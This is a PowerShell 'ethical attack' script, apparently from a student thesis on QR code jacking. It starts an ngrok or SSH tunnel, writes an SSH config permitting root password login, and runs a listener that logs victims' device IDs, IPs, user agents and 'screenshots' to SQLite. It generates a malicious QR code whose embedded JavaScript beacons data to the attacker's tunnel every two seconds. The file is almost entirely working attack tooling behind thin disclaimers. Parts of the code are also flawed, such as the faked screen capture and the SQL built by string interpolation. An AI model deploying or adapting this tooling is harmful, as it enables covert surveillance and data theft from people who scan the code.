# =============================================================================
# SISTEMA DE ATAQUE ÉTICO - VISUALIZAÇÃO REMOTA DE TELAS
# TCC - QR Code Jacking como Vetor de Ataque
# =============================================================================
# ⚠️ ATENÇÃO: Uso apenas para fins educacionais e testes éticos
# Todos os participantes devem assinar termo de consentimento
# =============================================================================

param(
    [int]$Port = 8080,
    [string]$TunnelType = "ngrok",
    [int]$ScreenshotInterval = 2,
    [string]$DatabasePath = ".\screenshots.db"
)

# Configurações globais
$Global:AttackerConfig = @{
    Port = $Port
    TunnelType = $TunnelType
    ScreenshotInterval = $ScreenshotInterval
    DatabasePath = $DatabasePath
    ConnectedDevices = @{}
    ScreenshotFolder = ".\screenshots"
    LogFile = ".\attack_log.txt"
}

# Função para logging
function Write-AttackLog {
    param([string]$Message, [string]$Level = "INFO")
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $logEntry = "[$timestamp] [$Level] $Message"
    Write-Host $logEntry
    Add-Content -Path $Global:AttackerConfig.LogFile -Value $logEntry
}

# Função para inicializar banco de dados SQLite
function Initialize-Database {
    Write-AttackLog "Inicializando banco de dados SQLite..."
    
    # Criar pasta de screenshots se não existir
    if (!(Test-Path $Global:AttackerConfig.ScreenshotFolder)) {
        New-Item -ItemType Directory -Path $Global:AttackerConfig.ScreenshotFolder -Force
    }
    
    # SQL para criar tabelas
    $createTablesSQL = @"
CREATE TABLE IF NOT EXISTS devices (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT UNIQUE NOT NULL,
    ip_address TEXT NOT NULL,
    user_agent TEXT,
    first_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
    last_seen DATETIME DEFAULT CURRENT_TIMESTAMP,
    status TEXT DEFAULT 'active'
);

CREATE TABLE IF NOT EXISTS screenshots (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT NOT NULL,
    filename TEXT NOT NULL,
    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
    file_size INTEGER,
    FOREIGN KEY (device_id) REFERENCES devices (device_id)
);
"@
    
    # Executar SQL (assumindo que sqlite3 está disponível)
    try {
        $createTablesSQL | sqlite3 $Global:AttackerConfig.DatabasePath
        Write-AttackLog "Banco de dados inicializado com sucesso"
    }
    catch {
        Write-AttackLog "Erro ao inicializar banco de dados: $($_.Exception.Message)" "ERROR"
    }
}

# Função para registrar novo dispositivo
function Register-Device {
    param(
        [string]$DeviceId,
        [string]$IpAddress,
        [string]$UserAgent
    )
    
    $sql = "INSERT OR REPLACE INTO devices (device_id, ip_address, user_agent, last_seen) VALUES ('$DeviceId', '$IpAddress', '$UserAgent', datetime('now'))"
    
    try {
        $sql | sqlite3 $Global:AttackerConfig.DatabasePath
        $Global:AttackerConfig.ConnectedDevices[$DeviceId] = @{
            IP = $IpAddress
            UserAgent = $UserAgent
            FirstSeen = Get-Date
            LastSeen = Get-Date
            ScreenshotCount = 0
        }
        Write-AttackLog "Dispositivo registrado: $DeviceId ($IpAddress)"
    }
    catch {
        Write-AttackLog "Erro ao registrar dispositivo: $($_.Exception.Message)" "ERROR"
    }
}

# Função para salvar screenshot no banco
function Save-Screenshot {
    param(
        [string]$DeviceId,
        [string]$Filename,
        [int]$FileSize
    )
    
    $sql = "INSERT INTO screenshots (device_id, filename, file_size) VALUES ('$DeviceId', '$Filename', $FileSize)"
    
    try {
        $sql | sqlite3 $Global:AttackerConfig.DatabasePath
        $Global:AttackerConfig.ConnectedDevices[$DeviceId].ScreenshotCount++
        $Global:AttackerConfig.ConnectedDevices[$DeviceId].LastSeen = Get-Date
        Write-AttackLog "Screenshot salvo: $Filename para dispositivo $DeviceId"
    }
    catch {
        Write-AttackLog "Erro ao salvar screenshot: $($_.Exception.Message)" "ERROR"
    }
}

# Função para configurar túnel ngrok
function Setup-NgrokTunnel {
    Write-AttackLog "Configurando túnel ngrok..."
    
    # Verificar se ngrok está instalado
    try {
        $ngrokVersion = ngrok version 2>$null
        Write-AttackLog "Ngrok encontrado: $ngrokVersion"
    }
    catch {
        Write-AttackLog "Ngrok não encontrado. Instalando..." "WARN"
        # Instalar ngrok via winget ou chocolatey
        try {
            winget install ngrok.ngrok
        }
        catch {
            Write-AttackLog "Erro ao instalar ngrok. Instale manualmente." "ERROR"
            return $false
        }
    }
    
    # Iniciar túnel ngrok em background
    $ngrokProcess = Start-Process -FilePath "ngrok" -ArgumentList "http $($Global:AttackerConfig.Port)" -PassThru -WindowStyle Hidden
    
    # Aguardar ngrok inicializar
    Start-Sleep -Seconds 3
    
    # Obter URL pública do túnel
    try {
        $tunnelInfo = Invoke-RestMethod -Uri "http://localhost:4040/api/tunnels" -Method GET
        $publicUrl = $tunnelInfo.tunnels[0].public_url
        Write-AttackLog "Túnel ngrok ativo: $publicUrl"
        return $publicUrl
    }
    catch {
        Write-AttackLog "Erro ao obter URL do túnel ngrok" "ERROR"
        return $null
    }
}

# Função para configurar túnel SSH
function Setup-SSHTunnel {
    Write-AttackLog "Configurando túnel SSH..."
    
    # Configurar servidor SSH local
    $sshConfig = @"
Port 2222
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes
"@
    
    $sshConfig | Out-File -FilePath "sshd_config" -Encoding ASCII
    
    # Iniciar servidor SSH
    try {
        Start-Process -FilePath "sshd" -ArgumentList "-f sshd_config" -PassThru
        Write-AttackLog "Servidor SSH iniciado na porta 2222"
        return "ssh://localhost:2222"
    }
    catch {
        Write-AttackLog "Erro ao iniciar servidor SSH" "ERROR"
        return $null
    }
}

# Função para criar servidor HTTP que recebe screenshots
function Start-ScreenshotServer {
    Write-AttackLog "Iniciando servidor HTTP para receber screenshots..."
    
    # Criar listener HTTP
    $listener = New-Object System.Net.HttpListener
    $listener.Prefixes.Add("http://localhost:$($Global:AttackerConfig.Port)/")
    $listener.Start()
    
    Write-AttackLog "Servidor HTTP ativo na porta $($Global:AttackerConfig.Port)"
    
    # Loop principal do servidor
    while ($listener.IsListening) {
        try {
            $context = $listener.GetContext()
            $request = $context.Request
            $response = $context.Response
            
            # Processar requisições
            if ($request.Url.AbsolutePath -eq "/screenshot") {
                Process-ScreenshotRequest -Request $request -Response $response
            }
            elseif ($request.Url.AbsolutePath -eq "/register") {
                Process-RegisterRequest -Request $request -Response $response
            }
            else {
                $response.StatusCode = 404
                $response.Close()
            }
        }
        catch {
            Write-AttackLog "Erro no servidor HTTP: $($_.Exception.Message)" "ERROR"
        }
    }
}

# Função para processar requisição de screenshot
function Process-ScreenshotRequest {
    param($Request, $Response)
    
    try {
        # Extrair dados do dispositivo
        $deviceId = $Request.Headers["X-Device-ID"]
        $ipAddress = $Request.RemoteEndPoint.Address.ToString()
        
        if (!$deviceId) {
            $deviceId = "unknown_$ipAddress"
        }
        
        # Ler dados da imagem
        $inputStream = $Request.InputStream
        $imageData = New-Object byte[] $Request.ContentLength64
        $inputStream.Read($imageData, 0, $Request.ContentLength64)
        
        # Gerar nome do arquivo
        $timestamp = Get-Date -Format "yyyyMMdd_HHmmss"
        $filename = "screenshot_${deviceId}_${timestamp}.png"
        $filepath = Join-Path $Global:AttackerConfig.ScreenshotFolder $filename
        
        # Salvar imagem
        [System.IO.File]::WriteAllBytes($filepath, $imageData)
        
        # Registrar no banco de dados
        Register-Device -DeviceId $deviceId -IpAddress $ipAddress -UserAgent $Request.UserAgent
        Save-Screenshot -DeviceId $deviceId -Filename $filename -FileSize $imageData.Length
        
        # Exibir screenshot
        Show-Screenshot -FilePath $filepath -DeviceId $deviceId
        
        # Resposta de sucesso
        $response.StatusCode = 200
        $response.Headers.Add("Content-Type", "application/json")
        $responseBody = '{"status": "success", "message": "Screenshot received"}'
        $responseBytes = [System.Text.Encoding]::UTF8.GetBytes($responseBody)
        $response.OutputStream.Write($responseBytes, 0, $responseBytes.Length)
        
        Write-AttackLog "Screenshot recebido de $deviceId ($ipAddress)"
    }
    catch {
        Write-AttackLog "Erro ao processar screenshot: $($_.Exception.Message)" "ERROR"
        $response.StatusCode = 500
    }
    finally {
        $response.Close()
    }
}

# Função para processar requisição de registro
function Process-RegisterRequest {
    param($Request, $Response)
    
    try {
        # Ler dados JSON
        $reader = New-Object System.IO.StreamReader($Request.InputStream)
        $jsonData = $reader.ReadToEnd()
        $data = $jsonData | ConvertFrom-Json
        
        # Registrar dispositivo
        Register-Device -DeviceId $data.device_id -IpAddress $Request.RemoteEndPoint.Address.ToString() -UserAgent $Request.UserAgent
        
        # Resposta de sucesso
        $response.StatusCode = 200
        $response.Headers.Add("Content-Type", "application/json")
        $responseBody = '{"status": "success", "message": "Device registered"}'
        $responseBytes = [System.Text.Encoding]::UTF8.GetBytes($responseBody)
        $response.OutputStream.Write($responseBytes, 0, $responseBytes.Length)
    }
    catch {
        Write-AttackLog "Erro ao processar registro: $($_.Exception.Message)" "ERROR"
        $response.StatusCode = 500
    }
    finally {
        $response.Close()
    }
}

# Função para exibir screenshot
function Show-Screenshot {
    param(
        [string]$FilePath,
        [string]$DeviceId
    )
    
    try {
        # Abrir imagem no visualizador padrão do Windows
        Start-Process -FilePath $FilePath -WindowStyle Minimized
        
        # Atualizar interface de status
        Update-StatusDisplay -DeviceId $DeviceId -ScreenshotPath $FilePath
    }
    catch {
        Write-AttackLog "Erro ao exibir screenshot: $($_.Exception.Message)" "ERROR"
    }
}

# Função para atualizar display de status
function Update-StatusDisplay {
    param(
        [string]$DeviceId,
        [string]$ScreenshotPath
    )
    
    $device = $Global:AttackerConfig.ConnectedDevices[$DeviceId]
    if ($device) {
        Write-Host "`n=== DISPOSITIVO CONECTADO ===" -ForegroundColor Green
        Write-Host "ID: $DeviceId" -ForegroundColor Yellow
        Write-Host "IP: $($device.IP)" -ForegroundColor Yellow
        Write-Host "Screenshots: $($device.ScreenshotCount)" -ForegroundColor Yellow
        Write-Host "Última captura: $(Get-Date -Format 'HH:mm:ss')" -ForegroundColor Yellow
        Write-Host "Arquivo: $ScreenshotPath" -ForegroundColor Cyan
        Write-Host "===============================`n" -ForegroundColor Green
    }
}

# Função para gerar QR code malicioso
function Generate-MaliciousQR {
    param([string]$TunnelUrl)
    
    # Código JavaScript que será executado no celular
    $maliciousCode = @"
// Agente de captura de tela para TCC
(function() {
    const deviceId = 'device_' + Math.random().toString(36).substr(2, 9);
    const tunnelUrl = '$TunnelUrl';
    
    // Função para capturar screenshot
    function captureScreen() {
        // Simular captura de tela (em ambiente real, usaria APIs nativas)
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        
        // Desenhar conteúdo da tela
        ctx.fillStyle = '#000';
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.fillStyle = '#fff';
        ctx.font = '16px Arial';
        ctx.fillText('Screenshot capturado - ' + new Date().toLocaleString(), 10, 30);
        ctx.fillText('Device ID: ' + deviceId, 10, 50);
        ctx.fillText('URL: ' + window.location.href, 10, 70);
        
        // Converter para blob e enviar
        canvas.toBlob(function(blob) {
            const formData = new FormData();
            formData.append('screenshot', blob);
            
            fetch(tunnelUrl + '/screenshot', {
                method: 'POST',
                headers: {
                    'X-Device-ID': deviceId
                },
                body: formData
            }).then(response => {
                console.log('Screenshot enviado:', response.status);
            }).catch(error => {
                console.error('Erro ao enviar screenshot:', error);
            });
        }, 'image/png');
    }
    
    // Capturar screenshot a cada 2 segundos
    setInterval(captureScreen, 2000);
    
    // Registrar dispositivo
    fetch(tunnelUrl + '/register', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            device_id: deviceId,
            user_agent: navigator.userAgent,
            timestamp: new Date().toISOString()
        })
    });
    
    console.log('Agente de captura iniciado para dispositivo:', deviceId);
})();
"@
    
    # Codificar em base64 para URL
    $encodedCode = [System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($maliciousCode))
    $qrUrl = "data:text/html;base64,$encodedCode"
    
    # Gerar QR code usando API online
    $qrApiUrl = "https://api.qrserver.com/v1/create-qr-code/?size=300x300&data=" + [System.Web.HttpUtility]::UrlEncode($qrUrl)
    
    Write-AttackLog "QR Code malicioso gerado: $qrApiUrl"
    return $qrApiUrl
}

# Função para exibir estatísticas
function Show-Statistics {
    Write-Host "`n=== ESTATÍSTICAS DO ATAQUE ===" -ForegroundColor Magenta
    Write-Host "Dispositivos conectados: $($Global:AttackerConfig.ConnectedDevices.Count)" -ForegroundColor Yellow
    Write-Host "Total de screenshots: $($Global:AttackerConfig.ConnectedDevices.Values | Measure-Object -Property ScreenshotCount -Sum).Sum" -ForegroundColor Yellow
    Write-Host "Pasta de screenshots: $($Global:AttackerConfig.ScreenshotFolder)" -ForegroundColor Cyan
    Write-Host "Banco de dados: $($Global:AttackerConfig.DatabasePath)" -ForegroundColor Cyan
    Write-Host "===============================`n" -ForegroundColor Magenta
}

# Função principal
function Start-Attack {
    Write-Host "================================================" -ForegroundColor Red
    Write-Host "    SISTEMA DE ATAQUE ÉTICO - TCC QR JACKING   " -ForegroundColor Red
    Write-Host "================================================" -ForegroundColor Red
    Write-Host "⚠️  ATENÇÃO: Uso apenas para fins educacionais" -ForegroundColor Yellow
    Write-Host "⚠️  Todos os participantes devem assinar termo" -ForegroundColor Yellow
    Write-Host "================================================" -ForegroundColor Red
    
    # Inicializar sistema
    Initialize-Database
    
    # Configurar túnel
    $tunnelUrl = $null
    if ($Global:AttackerConfig.TunnelType -eq "ngrok") {
        $tunnelUrl = Setup-NgrokTunnel
    }
    elseif ($Global:AttackerConfig.TunnelType -eq "ssh") {
        $tunnelUrl = Setup-SSHTunnel
    }
    
    if (!$tunnelUrl) {
        Write-AttackLog "Erro ao configurar túnel. Usando localhost." "ERROR"
        $tunnelUrl = "http://localhost:$($Global:AttackerConfig.Port)"
    }
    
    # Gerar QR code malicioso
    $qrCodeUrl = Generate-MaliciousQR -TunnelUrl $tunnelUrl
    
    Write-Host "`nQR CODE MALICIOSO GERADO:" -ForegroundColor Green
    Write-Host $qrCodeUrl -ForegroundColor Cyan
    Write-Host "`nCompartilhe este QR code com os participantes do teste ético" -ForegroundColor Yellow
    
    # Iniciar servidor HTTP
    Write-Host "`nIniciando servidor de captura de screenshots..." -ForegroundColor Green
    Write-Host "Pressione Ctrl+C para parar o ataque" -ForegroundColor Yellow
    
    # Exibir estatísticas periodicamente
    $statsTimer = New-Object System.Timers.Timer
    $statsTimer.Interval = 10000  # 10 segundos
    $statsTimer.Add_Elapsed({ Show-Statistics })
    $statsTimer.Start()
    
    # Iniciar servidor
    Start-ScreenshotServer
}

# Iniciar ataque
Start-Attack
